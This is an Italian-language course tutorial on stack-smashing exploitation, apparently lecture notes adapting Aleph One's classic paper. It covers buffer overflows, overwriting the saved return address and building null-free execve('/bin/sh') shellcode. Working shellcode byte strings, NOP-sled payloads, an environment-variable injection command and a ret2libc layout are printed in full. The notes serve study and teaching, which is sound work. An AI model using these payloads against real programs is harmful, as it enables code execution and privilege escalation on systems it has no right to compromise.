# Stack smashing
| [Torna su](/binary-vulnerabilities)|
|------------------------------|
> **Prerequisiti**
>
> [Assunzioni del corso](/Assumptions.md)
>
> [Assembly x86](/x86/x86_ISA.md)
> 
> [ABI](/x86/x86_ABI.md)
> 
> [Binari ELF](/x86/abi/ELFs.md)
>
> [Chiamata di funzione _cdecl](/x86/abi/FunctionCall.md)
>
> [Debugging](/x86/Debugging.md)

## Introduzione
In C, diverse funzioni standard riempono un buffer (un array) senza effettivamente controllarne le dimensioni e senza porre limiti sul numero di caratteri in input: `strcpy`, `strcat`, `fgets`, `gets`, `sprintf`, `scanf`, ecc.
Se al momento del caricamento di un array, il contenuto inserito "straborda" (è di dimensioni maggiori di quelle allocate inizialmente per l'array) di fatto il contenuto continua l'allocazione sullo stack corrompendo valori già presenti.

Esempio: consideriamo
```
  char buf[8];
  gets(buf);
```
Lo stato dello stack prima della `gets()` è:
```
INDIRIZZI ALTI

|----------------------| <- ebp
|   words gia allocate |
|----------------------| 
|         buf[4-7]     |
|----------------------|
|         buf[0-3]     |
|----------------------| <- esp

INDIRIZZI BASSI
```
Ora consideriamo di inserire **più di 8 caratteri**: lo stato dello stack a questo punto sarà:
```
INDIRIZZI ALTI

|----------------------| <- ebp
|   AAAds gia allocate |
|----------------------|               ^
|         AAAA         |               |
|----------------------|               | Direzione di caricamento
|         AAAA         |               |
|----------------------| <- esp        |

INDIRIZZI BASSI
```
Il contenuto delle words già presenti sullo stack è stato sovrascritto!

Nella sezione [**ABI**](/x86/x86_ABI.md) abbiamo visto che la poszione delle variabili sullo stack durante una [chiamata di funzione](/x86/abi/FunctionCall.md) è definita ed è sempre quella: **cosa succederebbe allora se sovrascrivessimo lo stack fino a modificare il valore di EIP?**

## Fase 1: buffer overflow (come sovrascriviamo)
> [Rivedi la struttura dei file ELF](/x86/abi/ELFs.md#struttura)

Definiamo **buffer overflow** quanto descritto sopra: il contenuto da inserire nel buffer "straborda" dallo spazio allocato. Questo comporta la sovracsrittura di valori precedentemente allocati. Se il contenuto è talmente lungo da raggiungere EIP salvato abbiamo, al rientro dalla funzione (che può anche essere il `main`, in quanto è invocato da `_start`), una classica **Segmentation fault**, in quanto il "nuovo" indirizzo presente in EIP non è la next instruction di `_start` ma un valore causale (che può appartenere ad altre aree di memoria o essere addirittura fuori dallo spazio di indirizzi virtuali).

> _start è il vero punto d’ingresso del programma a runtime, e (tra le altre cose) invoca main. È definito nella libreria **libc** fornita dal Linker.

Proviamo a modificare in maniera consapevole EIP. Ad esempio:
```
void function(int a, int b, int c) {
        char buffer1[5];
        char buffer2[10];
        int *ret;

        ret = (int *)(buffer1 + OFFSET);   //qui ora c'è $EIP del callee (main)
        (*ret) += 10;                       //incremento di 4 word (2 istruzioni), 4 word = 4*16 bit = 2*32 bit
}

void main(){
        int x;

        x = 0;
        function(1,2,3);
        x = 1;                             //istruzione da saltare, EIP originale
        printf("%d\n", x);                 //nuovo EIP
}

```
> [Rivedi come compilare](/Assumptions.md#Compilazione)

> [Rivedi come usare il debugger](/x86/Debugger.md)

_Domanda 1_: perché per saltare **1 istruzione C** dovremmo incrementare EIP di **2 istruzioni**? La risposta è che bisogna pensare in Assembly. Disassemblando il main vediamo:
```
pwndbg> disass main
Dump of assembler code for function main:
   0x0804918f <+0>:     push   ebp
   0x08049190 <+1>:     mov    ebp,esp
   0x08049192 <+3>:     push   ebx
   0x08049193 <+4>:     sub    esp,0x4
   0x08049196 <+7>:     call   0x80490a0 <__x86.get_pc_thunk.bx>
   0x0804919b <+12>:    add    ebx,0x2e59
   0x080491a1 <+18>:    mov    DWORD PTR [ebp-0x8],0x0
   0x080491a8 <+25>:    push   0x3
   0x080491aa <+27>:    push   0x2
   0x080491ac <+29>:    push   0x1
   0x080491ae <+31>:    call   0x8049166 <function>                        //ritorno dalla funzione
   0x080491b3 <+36>:    add    esp,0xc                                     //ISTRUZIONE DA SALTARE
   0x080491b6 <+39>:    mov    DWORD PTR [ebp-0x8],0x1                     //ISTRUZIONE DA SALTARE
   0x080491bd <+46>:    push   DWORD PTR [ebp-0x8]
   0x080491c0 <+49>:    lea    eax,[ebx-0x1fec]
   0x080491c6 <+55>:    push   eax
   0x080491c7 <+56>:    call   0x8049040 <printf@plt>
   0x080491cc <+61>:    add    esp,0x8
   0x080491cf <+64>:    nop
   0x080491d0 <+65>:    mov    ebx,DWORD PTR [ebp-0x4]
   0x080491d3 <+68>:    leave
   0x080491d4 <+69>:    ret
End of assembler dump.
```

> **Nota bene**: questo codice assembly l'ho generato sulla VM del corso. Nel [paper di aleph01](http://phrack.org/issues/49/14.html#article) lui fa solo +8, ma in questo caso il valore corretto è +10 perché bisogna saltare dalla <main+36> (eip originale) alla <main+46> (che va eseguita).

> **Nota bene**: il fatto che le istruzioni non abbiano mai esattamente 4 byte di distanza ma dipenda da istruzione ad istruzione è conseguenza del fatto che la memoria centrale è indirizzata al byte (non al "quadribyte").

_Domanda 2_: di quale OFFSET dobbiamo incrementare `*ret`? In `*ret` abbiamo caricato il valore del puntatore buffer1 (la "cima" dell'array)
- 5 word = 8 byte allocati (4 byte per le prime 4 celle, 4 per la quinta),
- poi abbiamo EBP salvato (altri 4 byte)
- e poi EIP
in teoria **+12**. Verifichiamo:
```
 pwndbg> p/x $ebp                        //di fatto, ebp del chiamato contiene l'indirizzo dove è contenuto ebp del chiamante
       $1 = 0xffffd23c
 pwndbg> p/x $ebp + 0x04                 //indirizzo di eip salvato (non accessibile direttamente)
       $2 = 0xffffd240
 pwndbg> p/x &buffer1 
       $3 = 0xffffd233
 pwndbg> p/x 0xffffd240 - 0xffffd233
       $4 = 0xd                          //12!
```

Se compiliamo e eseguiamo, vediamo:
```
$ ./example.out
0
```
Ha saltato `x = 1;` !

## Fase 2: shellcode (cosa inseriamo)
A questo punto ci chiediamo cosa vorremmo eseguire. La scelta è una **shell** così da poter eseguire tutti i comandi che vogliamo. Ma se il codice che stiamo exploitando non contiene alcuna chiamata alla shell, come possiamo ottenerla? Se potessimo iniettare del codice che lancia una shell, potremmo poi modificare l'EIP in modo che esegua quel codice iniettato. L'idea finale a questo punto diventa:
> **Inserire il codice che vogliamo eseguire in un buffer e sovrascrivere l'indirizzo di ritorno in modo che punti all'interno del buffer stesso**

### main
Cominciano scrivendo il codice che vogliamo eseguire, una semplice `execve` che lanci una shell:
> Execve: esegue un programma dato il suo percorso
> 
> int execve(const char *pathname,char *const argv[],char *const envp[])
>
> - argv[] sono gli argomenti da dare all'eseguibile in pathname
>
> - envp[] le variabili d'ambiente

```
#include<stdio.h>

void main() {
        char *name[2];

        name[0] = "/bin/sh";
        name[1] = NULL;
        execve(name[0], name, NULL);

}
```
>**Nota bene**: di seguito metterò il sorgente direttamente dal [paper di aleph01](http://phrack.org/issues/49/14.html#article). Compilando il codice sopra otterremmo un codice assembly leggermente diverso a causa delle differenze delle versioni di gcc (e non a causa delle modalità definite, che sono identiche! 32 bit, no PIE, no ASLR, ...).
> In fondo a noi interessa studiare come viene tradotto in modo da scrivere un codice **direttamente** in Assembly che replichi lo stesso comportamento. Questo verrà eseguito comunque su qualsiasi hardware costruito su piattaforma x86 che implementi la stessa ABI

```
(gdb) disassemble main
Dump of assembler code for function main:
0x8000130 <main>:       pushl  %ebp                                // function prologue: salva EBP vecchio
0x8000131 <main+1>:     movl   %esp,%ebp                           // function prologue: nuovo EBP
0x8000133 <main+3>:     subl   $0x8,%esp                           // function prologue: alloca name[2]
0x8000136 <main+6>:     movl   $0x80027b8,0xfffffff8(%ebp)         //copia l'indirizzo di "/bin/sh" ($0x80027b8) in name[0]
0x800013d <main+13>:    movl   $0x0,0xfffffffc(%ebp)               //copia NULL in name[1]
0x8000144 <main+20>:    pushl  $0x0                                // push sullo stack terzo parametro (NULL)
0x8000146 <main+22>:    leal   0xfffffff8(%ebp),%eax               /* push sullo stack secondo parametro (name):
                                                                      indirizzo di name[0] in %eax*/
0x8000149 <main+25>:    pushl  %eax                                // push sullo stack secondo parametro (name)
0x800014a <main+26>:    movl   0xfffffff8(%ebp),%eax               /* push sullo stack primo parametro (name[0]):
                                                                      contenuto di name[0] in %eax*/
0x800014d <main+29>:    pushl  %eax                                // push sullo stack primo parametro (name[0])
0x800014e <main+30>:    call   0x80002bc <__execve>                // call
0x8000153 <main+35>:    addl   $0xc,%esp
0x8000156 <main+38>:    movl   %ebp,%esp
0x8000158 <main+40>:    popl   %ebp
0x8000159 <main+41>:    ret
End of assembler dump.
```

### execve
```
(gdb) disassemble __execve
Dump of assembler code for function __execve:
0x80002bc <__execve>:   pushl  %ebp                      // function prologue     
0x80002bd <__execve+1>: movl   %esp,%ebp                 // function prologue
0x80002bf <__execve+3>: pushl  %ebx                      // function prologue (callee-saved, ricorda le calling conventions)
0x80002c0 <__execve+4>: movl   $0xb,%eax                 /* copia 11 (0xb) in %eax
                                                            11 è l'identificativo di execve nella syscall table
                                                            serve al kernel per sapere quale istruzione eseguire
                                                            (altri dettagli non ci interessano) */
0x80002c5 <__execve+9>: movl   0x8(%ebp),%ebx            // copia indirizzo di "/bin/sh" in EBX
0x80002c8 <__execve+12>: movl   0xc(%ebp),%ecx           // copia indirizzo di name[] in ECX
0x80002cb <__execve+15>: movl   0x10(%ebp),%edx          // copia indirizzo di NULL in EDX
                                                         /* questo è previso da libc: trasferisce gli argomenti della syscall
                                                            nei registri %eax, %ebx, %ecx, %edx secondo l’ABI x86.
                                                            è il modo in cui si passa in kernel mode */
0x80002ce <__execve+18>: int    $0x80                    // invocazione syscall
...                                                      // istruzioni al ritorno che non ci interessano
End of assembler dump.
```

Quindi quello che vogliamo è:
1. avere una stringa `"/bin/sh"` da qualche parte in memoria, e una word NULL all'indirizzo subito successivo (name[0] e name[1])
2. avere l'indirizzo di tale stringa (l'indirizzo di NULL tanto è quello immediatamente successivo)
3. copiare 11 ($0xb) in EAX (come in `<__execve+4>`)
4. copiare l'indirizzo dell'indirizzo di tale stringa in EBX (come in `<__execve+9>`)
5. copiare l'indirizzo di tale stringa in ECX (come in `<__execve+12>`)
6. copiare l'indirizzo della word NULL (immediatamente successiva) in EDX (come in `<__execve+15>`)
7. eseguire `int $0x80`

In estrema sintesi, vogliamo lanciare execve direttamente in Assembly.

Ma dobbiamo considerare anche come ritornare dall'invocazione in maniera pulita.

### exit
```
#include <stdio.h>

void main() {
        exit(0);
}
```
```
(gdb) disassemble _exit
Dump of assembler code for function _exit:
0x800034c <_exit>:      pushl  %ebp                      //function prologue
0x800034d <_exit+1>:    movl   %esp,%ebp                 //function prologue
0x800034f <_exit+3>:    pushl  %ebx                      //function prologue (callee-saved, ricorda le calling conventions)
0x8000350 <_exit+4>:    movl   $0x1,%eax                 // carica 1 in EAX
0x8000355 <_exit+9>:    movl   0x8(%ebp),%ebx            /* carica l'exit code (il parametro passante dal callee,
                                                            in questo caso 0, gia caricato sopra EBP) in EBX */
0x8000358 <_exit+12>:   int    $0x80                     // int 0x80
...                                                      // istruzioni al ritorno che non ci interessano
End of assembler dump.
```

La lista di passi ora è:
1. avere una stringa `"/bin/sh"` da qualche parte in memoria, e una word NULL all'indirizzo subito successivo (name[0] e name[1])
2. avere l'indirizzo di tale stringa (l'indirizzo di NULL tanto è quello immediatamente successivo)
3. copiare 11 ($0xb) in EAX (come in `<__execve+4>`)
4. copiare l'indirizzo dell'indirizzo di tale stringa in EBX (come in `<__execve+9>`)
5. copiare l'indirizzo di tale stringa in ECX (come in `<__execve+12>`)
6. copiare l'indirizzo della word NULL (immediatamente successiva) in EDX (come in `<__execve+15>`)
7. eseguire `int $0x80`
8. copiare 0x1 in EAX
9. copiare 0x0 in EBX (uscita pulita)
10. eseguire `int $0x80`

Iniziamo a tradurlo in assembly:
```
movl   string_addr,string_addr_addr #1.
movb   $0x0,null_byte_addr          #1.
movl   $0x0,null_addr               #2.
movl   $0xb,%eax                    #3.
movl   string_addr,%ebx             #4.
leal   string_addr,%ecx             #5.
leal   null_string,%edx             #6.
int    $0x80                        #7.
movl   $0x1, %eax                   #8.
movl   $0x0, %ebx                   #9.
int    $0x80                        #10.
/bin/sh string goes here.           
```

Il problema che abbiamo ora è che non sappiamo quale spazio di indirizzi di memoria verrà assegnato a questo codice, né sappiamo l'indirizzo di `"/bin/sh"` (sappiamo solo che sarà appena dopo).

### Jump & Call
La soluzione è la cosiddetta tecnica Jump & Call: saltare di un certo offset ad un'istruzione CALL. Questa [pusha automaticamente l'indirizzo della prossima istruzione (il contenuto di EIP) sullo stack](/x86/x86_ISA.md#istruzioni-di-controllo) Ma se noi abbiamo messo come prossima istruzione dopo CALL proprio la stringa `"/bin/sh"`, di fatto abbiamo sullo stack proprio l'indirizzo ad essa. A questo punto ci basta fare una `pop` in un registro a scelta. In sintesi:
```
 
  |------- jmp OFFSET_TO_CALL
  |        popl %ESI           <-----| in ESI ora c'è l'indirizzo della stringa
1:|                                  |2:
  |                                  |
  |------> call OFFSET_TO_POP -------|
           .string \"/bin/sh\"-------> contenuto in EIP, viene pushato sullo stack 

```
Calcolando gli offset in esadecimale, otteniamo:
```
jmp 0x2a               # 5 bytes
popl %esi              # 1 byte, conta l'offset da qui
movl %esi,0x8(%esi)    # 3 bytes
movb $0x0,0x7(%esi)    # 4 bytes
movl $0x0,0xc(%esi)    # 7 bytes
movl $0xb,%eax         # 5 bytes
movl %esi,%ebx         # 2 bytes
leal 0x8(%esi),%ecx    # 3 bytes
leal 0xc(%esi),%edx    # 3 bytes
int $0x80              # 2 bytes
movl $0x1, %eax        # 5 bytes
movl $0x0, %ebx        # 5 bytes
int $0x80              # 2 bytes -> tot. 42 byte  = 0x2A in hex.
call -0x2f             # 5 bytes -> -47 in decimale, 42 + 5
.string \"/bin/sh\"    # 8 bytes
```
Il passaggio finale sarebbe (salvarlo come file.asm e) compilare questo codice direttamente in assembly, in modo da recuperare il codice macchina:
```
$ as --32 shellcode.asm -o shellcode.out
$ objdump -d shellcode.out
shellcode:     file format elf32-i386


Disassembly of section .text:

00000000 <.text>:
 0:    e9 26 00 00 00        jmp 0x2a
 5:    5e                    pop %esi
 6:    89 76 08              mov %esi,0x8(%esi)
 9:    c6 46 07 00           movb $0x0,0x7(%esi)
 d:    c7 46 0c 00 00 00 00  movl $0x0,0xc(%esi)
 14:   b8 0b 00 00 00        mov $0xb,%eax
 19:   89 f3                 mov %esi,%ebx
 1b:   8d 4e 08              lea 0x8(%esi),%ecx
 1e:   8d 56 0c              lea 0xc(%esi),%edx
 21:   cd 80                 int $0x80
 23:   b8 01 00 00 00        mov $0x1,%eax
 28:   bb 00 00 00 00        mov $0x0,%ebx
 2d:   cd 80                 int $0x80
 2f:   e8 cd ff ff ff        call 0x1
 34:   2f                    das
 35:   62 69 6e              bound %ebp,0x6e(%ecx)
 38:   2f                    das
 39:   73 68                 jae 0xa3
```

> **Nota bene**: provare per credere! Viene sempre generato lo stesso codice macchina (compilando come sopra, 32 bit).

> **Nota bene**: dall'istruzione +2f in poi (inclusa) non ci interessa più, in quanto accoderemo direttamente la stringa "/bin/sh".

La sequenza di codice macchina la possiamo fornire come stringa ad un programma di test, ma abbiamo ancora un problema: la presenza degli 0, che interrompono la stringa (carattere terminatore `\0`).

### 0 Problem
Il problema della presenza degli 0 è risolvibile cercando di sostituire tutte le istruzioni che li introducono con analoghe. Di fatto, rimuovere qualsiasi immediate $0x0 dal codice assembly:
- le istruzioni:
  ```
  9: movb   $0x0,0x7(%esi)
  d: movl   $0x0,0xc(%esi) 
  ```
  diventano:
  ```
  xorl   %eax,%eax       # xor con se stesso, uguale a 0
  movb   %eax,0x7(%esi)  
  movl   %eax,0xc(%esi)
  ```
- l'istruzione:
  ```
  14: mov $0xb,%eax
  ```
  diventa:
  ```
  movb   $0xb,%al  # registro corto
  ```
- le istruzioni:
  ```
  23: movl   $0x1, %eax                    
  28: movl   $0x0, %ebx                    
  ```
  diventano:
  ``` 
  xorl   %ebx,%ebx
  movl   %ebx,%eax  # prima carica ebx
  inc    %eax       # istruzione "incrementa di 1 eax" 
  ```
Il risultato, ricompilando come sopra, è:
```
jmp 0x21             # 2 bytes
popl %esi            # 1 byte
movl %esi,0x8(%esi)  # 3 bytes
xorl %eax,%eax       # 2 bytes
movb %eax,0x7(%esi)  # 3 bytes
movl %eax,0xc(%esi)  # 3 bytes
movb $0xb,%al        # 2 bytes
movl %esi,%ebx       # 2 bytes
leal 0x8(%esi),%ecx  # 3 bytes
leal 0xc(%esi),%edx  # 3 bytes
int $0x80            # 2 bytes
xorl %ebx,%ebx       # 2 bytes
movl %ebx,%eax       # 2 bytes
inc %eax             # 1 byte
int $0x80            # 2 bytes
call -0x20           # 5 bytes
.string "/bin/sh"    # 8 bytes
```
```
0:    eb 1f            jmp 0x21                    \xeb\x1f
2:    5e               pop %esi                    \x5e
3:    89 76 08         mov %esi,0x8(%esi)          \x89\x76\x08
6:    31 c0            xor %eax,%eax               \x31\xc0
8:    88 46 07         mov %al,0x7(%esi)           \x88\x46\x07
b:    89 46 0c         mov %eax,0xc(%esi)          \x89\x46\x0c
e:    b0 0b            mov $0xb,%al                \xb0\x0b
10:   89 f3            mov %esi,%ebx               \x89\xf3
12:   8d 4e 08         lea 0x8(%esi),%ecx          \x8d\x4e\x08
15:   8d 56 0c         lea 0xc(%esi),%edx          \x8d\x56\x0c
18:   cd 80            int $0x80                   \xcd\x80
1a:   31 db            xor %ebx,%ebx               \x31\xdb
1c:   89 d8            mov %ebx,%eax               \x89\xd8
1e:   40               inc %eax                    \x40
1f:   cd 80            int $0x80                   \xcd
21:   e8 dc ff ff ff   call 0x2                    \x80\xe8\xdc\xff\xff\xff
[/bin/sh removed for brevity]                      /bin/sh
```
Ora, possiamo testare il tutto:
```
char shellcode[] =
 "\xeb\x1f\x5e\x89\x76\x08\x31\xc0\x88\x46\x07\x89\x46\x0c\xb0\x0b"
 "\x89\xf3\x8d\x4e\x08\x8d\x56\x0c\xcd\x80\x31\xdb\x89\xd8\x40\xcd"
 "\x80\xe8\xdc\xff\xff\xff/bin/sh";

void main(){
    int *ret;
    ret = (int *)&ret + 2;
    (*ret) = (int)shellcode;
}
```

> **Nota bene**: questo codice nelle versioni moderne di Linux **NON FUNZIONA**: shellcode viene allocato nella sezione .data, che non è eseguibile. Si può verificare con gdb che almeno raggiunge l'inizio dello shellcode, ma poi l'esecuzione va in Segmentantion fault. Invece la versione seguente, che alloca lo shellcode sullo stack (reso eseguibile da execstack) funziona:

```
#include<stdio.h>
char shellcode[] =
        "\xeb\x1f\x5e\x89\x76\x08\x31\xc0\x88\x46\x07\x89\x46\x0c\xb0\x0b"
        "\x89\xf3\x8d\x4e\x08\x8d\x56\x0c\xcd\x80\x31\xdb\x89\xd8\x40\xcd"
        "\x80\xe8\xdc\xff\xff\xff/bin/sh";

char large_string[128];                         

void main() {
  char buffer[96];                            
  int i;
  long *long_ptr = (long *) large_string;     

  for (i = 0; i < 32; i++)
    *(long_ptr + i) = (int) buffer;          /* riempiamo large_string di 128/4 indirizzi tutti uguali:
                                                sempre lo stesso! quello di buffer */

  for (i = 0; i < strlen(shellcode); i++)
    large_string[i] = shellcode[i];          /* riempiamo large_string con lo shellcode
                                                shellcode è piu corto di large_string
                                                quindi avremo concatenato DENTRO large_String
                                                shellcode.indirizzi_ripetuti_di_buffer. */
  strcpy(buffer,large_string);               /*copiamo large_string dentro buffer, in modo da
                                               sovrascrivere lo stack fino a eip
                                               e caricare in eip l'indirizzo del buffer stesso
                                               in modo che la prossima istruzione sia la buffer[0]
                                               ovvero proprio la prima istruzione dello shellcode */
}
```
> **Nota bene**: questo codice (compilato come già detto) nelle versioni moderne di Linux **FUNZIONA** ma se viene configurato il SetUID, se lanciato la shell che spawna sarà sempre lanciata con permessi user e non root: questo perché non viene permesso il SetUID su eseguibili compilati con execstack per motivi di sicurezza.

## Fase 3: exploit
Il codice descritto sopra è la simulazione di quello che vorremmo replicare con binari vulnerabili: fornire lo shellcode come stringa di caratteri in modo da riempire il buffer con shellcode + indirizzo dell'inizio del buffer ripetuto in coda (una di queste ripretizione andrà a coincidere esattamente con EIP salvato).
Nel codice sopra questo funziona ma eravamo a conoscenza di due dettagli fondamentali:
- l'indirizzo dello stack pointer del `main`
- e l'indirizzo dove è stato allocato il buffer sullo stack
di conseguenza, era facile calcolare l'**offset** esatto in modo da far "incastrare" esattamente l'indirizzo in coda del buffer.

Se vogliamo exploitare un binario non possiamo essere a conoscenza di questi dettagli. La soluzione è sfruttare l'istruzione `nop`: non potendo sapere esattamente quale sia l'indirizzo del buffer e di conseguenza quanto disti questo dall'indirizzo dove è salvato EIP, la soluzione è creare un codiddetto **nop padding** in testa al buffer in modo che non serva sovrascrivere in EIP _esattamente_ l'indirizzo di inizio buffer, bensì un'indirizzo "circa vicino": il program counter andrà ad eseguire le istruzioni `nop` a cascata finché non raggiungerà la prima istruzione dello shellcode. In un grafico:
```
INDIRIZZI ALTI

          |----------------------| 
----------|   IND. BUFFER        |
|         |----------------------| <- eip
|         |   IND. BUFFER        |
|         |----------------------| 
|         |          ...         |
|         |----------------------|
|         |       SHELLCODE      |
|         |----------------------|
|         |          ...         |
|         |----------------------|     ^
|         |       nop            |     |
|         |----------------------|     | lettura istruzioni
|-------->|       nop            |     |
          |----------------------| 

INDIRIZZI BASSI
```
Ovviamente si tratta di un metodo ad hoc per l'eseguibile da exploitare quindi le dimensioni del nop padding e l'indirizzo circa da sovrascrivere dipendono da caso per caso. [Secondo comunque le assunzioni del corso, essendo disabilitato l'ASLR](/Assumptions.md), l'indirizzo dell'ESP del `main` solitamente è circa lo stesso.

Lo shellcode infine sarà una cosa simile:
```
\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\
x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x9
0\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\
x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x9
0\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\
xeb\x1f\x5e\x89\x76\x08\x31\xc0\x88\x46\x07\x89\x46\x0c\xb0\x0b\x89\xf3\x8
d\x4e\x08\x8d\x56\x0c\xcd\x80\x31\xdb\x89\xd8\x40\xcd\x80\xe8\xdc\xff\xff\
xff/bin/sh\xb8\xf6\xff\xbf(INDIRIZZOBUFFER)(INDIRIZZOBUFFER)...
```

> **Punti di forza**: l'exploit è fattibile sia da remoto che in locale.
> 
> **Punti di debolezza**: il buffer deve essere grande a sufficienza, la memoria deve essere eseguibile e bisogna conoscere (all'incirca) l'indirizzo di memoria di buffer ed EIP salvato.
## Metodo alternativo 1: variabili d'ambiente
Un metodo alternativo, nel caso in cui il buffer non sia grande a sufficienza da contenere lo shellcode, è quello di sfruttare un'area di memoria grande a piacere: le variabili d'ambiente. Queste vengono allocate a runtime all'avvio sullo stack, secondo lo schema sotto:
```
INDIRIZZI ALTI

|----------------------| ------> INIZIO STACK
|   variabili ambiente |
|----------------------| 
|   variabili ambiente |      
|----------------------| <-----|
|       envp[N]        |       |
|----------------------|       |
|       ...            |       |
|----------------------|       |
|       envp[0]        |-------|
|----------------------|
|       0x0000000      | NULL terminator
|----------------------|
|       argv[argc-1]   |
|----------------------| 
|       ...            |
|----------------------|
|      argv[0]         |
|----------------------|
|      argc            |
|----------------------|
         |
     continuo stack

INDIRIZZI BASSI
```
Quindi, allocando l'exploit come variabile d'ambiente (la chiamiamo `$EGG`) avremo il codice posizionato sullo stack e puntato da una variabile contenuta in `*envp[]`:
```
$ export EGG=`echo
"\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\
x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x9
0\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\
x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x9
0\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\
xeb\x1f\x5e\x89\x76\x08\x31\xc0\x88\x46\x07\x89\x46\x0c\xb0\x0b\x89\xf3\x8
d\x4e\x08\x8d\x56\x0c\xcd\x80\x31\xdb\x89\xd8\x40\xcd\x80\xe8\xdc\xff\xff\
xff/bin/sh"`
# o come script:
$ export EGG=`python2 -c 'print "\x90"*300 +
"\xeb\x1f\x5e\x89\x76\x08\x31\xc0\x88\x46\x07\x89\x46\x0c\xb0\x0b\x89\xf3\
x8d\x4e\x08\x8d\x56\x0c\xcd\x80\x31\xdb\x89\xd8\x40\xcd\x80\xe8\xdc\xff\xf
f\xff/bin/sh"'`
# verifica
$ env
```
Runnando in GDB l'eseguibile da exploitare, è possibile identificare l'indirizzo di `$EGG` di fatto cercando direttamente il codice assembly e quindi trovando l'indirizzo dove inizia il nop sled (o **nop padding**). 

Ottenuto l'indirizzo (immaginiamo 0xbffff730, sicuramente sarà un'indirizzo dello stack molto alto), il punto finale sarà proprio iniettare nel buffer questo indirizzo in modo che vada a sovrascrivere EIP:
```
$ python -c "print ‘\x30\xf7\xff\xbf’ * 100" | ./exploitable-program
```
Graficamente:
```
INDIRIZZI ALTI

                |----------------------| 
                |      shellcode       |
            ^   |----------------------|
            |   |       0x90909090     |      
senso       |   |----------------------| 
lettura     |   |     EGG=0x90909090   |       
                |----------------------| <-----|  <- 0xbffff730
                |       ...            |       |
                |----------------------|       |
                |   \x30\xf7\xff\xbf   |-------| 
                |----------------------| <--------- ex EIP
                |   \x30\xf7\xff\xbf   |
                |----------------------|
                |   \x30\xf7\xff\xbf   |
                |----------------------| <--------- inizio buffer

INDIRIZZI BASSI
```

> **Punti di forza**: non ci sono limiti sulla memoria e possiamo conoscere esattamente l'indirizzo dello shellcode.
> 
> **Punti di debolezza**: è fattibile solo in locale, la memoria deve essere eseguibile e $EGG potrebbe essere rimossa durante l'esecuzione.

## Metodo alternativo 2: ret2libc (Return to libc)
L'idea è di sovrascrivere in EIP l'indirizzo di `system()` e preparare sopra l'invocazione di essa lo stack come se fosse una chiamata "pulita": l'indirizzo di `exit()` come EIP salvato simulato e l'indirizzo degli argomenti da passare (`/bin/sh`). Graficamente:
```
INDIRIZZI ALTI                | INDIRIZZI ALTI                |
                              |                               |
|----------------------|      | |----------------------|      | system() PROLOGUE:
|           arg        |      | |     *"/bin/sh"       |---|  |  - ARGS                          
|----------------------|      | |----------------------|   |  | 
|         arg          |      | |     *exit()          |   |  |  - EIP               
|----------------------|      | |----------------------|   |  |
|         EIP          |      | |     *system()        |   |  |  qui viene invocata system() e si trova gia lo stack pronto
|----------------------|      | |----------------------|   |  |                 
|         EBP          |      | |   (non ci interessa) |   |  |                 
|----------------------|      | |----------------------|   |  |              
|     buffer           |      | |         "/bin/sh"    |   |  |                 
|----------------------|      | |----------------------| <-|  |  
|     buffer           |      | |         AAAA         |      |                
|----------------------|      | |----------------------|      |
                              |                               |
INDIRIZZI BASSI               | INDIRIZZI BASSI               |
```

> **Punti di forza**: fattibile sia in remote che in locale, non serve rendere eseguibile la memoria
> 
> **Punti di debolezza**: bisogna preparare bene lo stack

## Mitigazioni
> [Vedi sezione **"Mitigazioni"**](./stack-smashing/Mitigations.md)
---
Fonti:

- ["Smashing the stack for fun and profit"](http://phrack.org/issues/49/14.html#article) di aleph1
- Slides e lezioni dal corso
- ["Return-to-libc / ret2libc"](https://www.ired.team/offensive-security/code-injection-process-injection/binary-exploitation/return-to-libc-ret2libc)
